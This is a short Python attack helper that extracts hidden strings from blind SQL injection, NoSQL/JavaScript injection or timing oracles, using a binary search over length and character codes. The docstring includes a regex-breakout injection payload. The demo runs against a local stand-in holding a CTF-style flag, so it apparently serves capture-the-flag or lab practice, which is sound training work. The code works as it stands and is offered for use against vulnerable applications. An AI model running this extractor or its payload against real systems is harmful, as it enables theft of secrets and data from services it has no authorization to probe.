"""Pull a hidden string out of any yes/no oracle with binary search.

Works for blind SQLi, NoSQL $where / JavaScript injection, timing oracles,
anything where you can ask "is <expression> true?". You provide:
  ask(condition: str) -> bool
and templates for the length and the i-th character code. About 7 requests
per character instead of ~95.

Example for a server-side JS regex breakout (input lands inside /.../i):
  wrap = lambda cond: f"x^/)||({cond})&&(/x^"
"""


def bsearch(ask, expr_gt, lo=0, hi=256):
    """Smallest v in [lo, hi] such that NOT (expr > v)."""
    while lo < hi:
        mid = (lo + hi) // 2
        if ask(expr_gt.format(v=mid)):
            lo = mid + 1
        else:
            hi = mid
    return lo


def extract(ask, length_gt, char_gt, max_len=512):
    """length_gt: e.g. "this.secret.length>{v}"
       char_gt:   e.g. "this.secret.charCodeAt({i})>{v}"  """
    n = bsearch(ask, length_gt, 0, max_len)
    out = ""
    for i in range(n):
        out += chr(bsearch(ask, char_gt.replace("{i}", str(i)), 0, 255))
        print(out, flush=True)
    return out


if __name__ == "__main__":
    SECRET = "flag{binary_search_beats_brute_force}"
    def ask(cond):     # local stand-in for the real oracle
        return eval(cond, {"SECRET": SECRET, "len": len, "ord": ord})
    print(extract(ask, "len(SECRET)>{v}", "ord(SECRET[{i}])>{v}"))
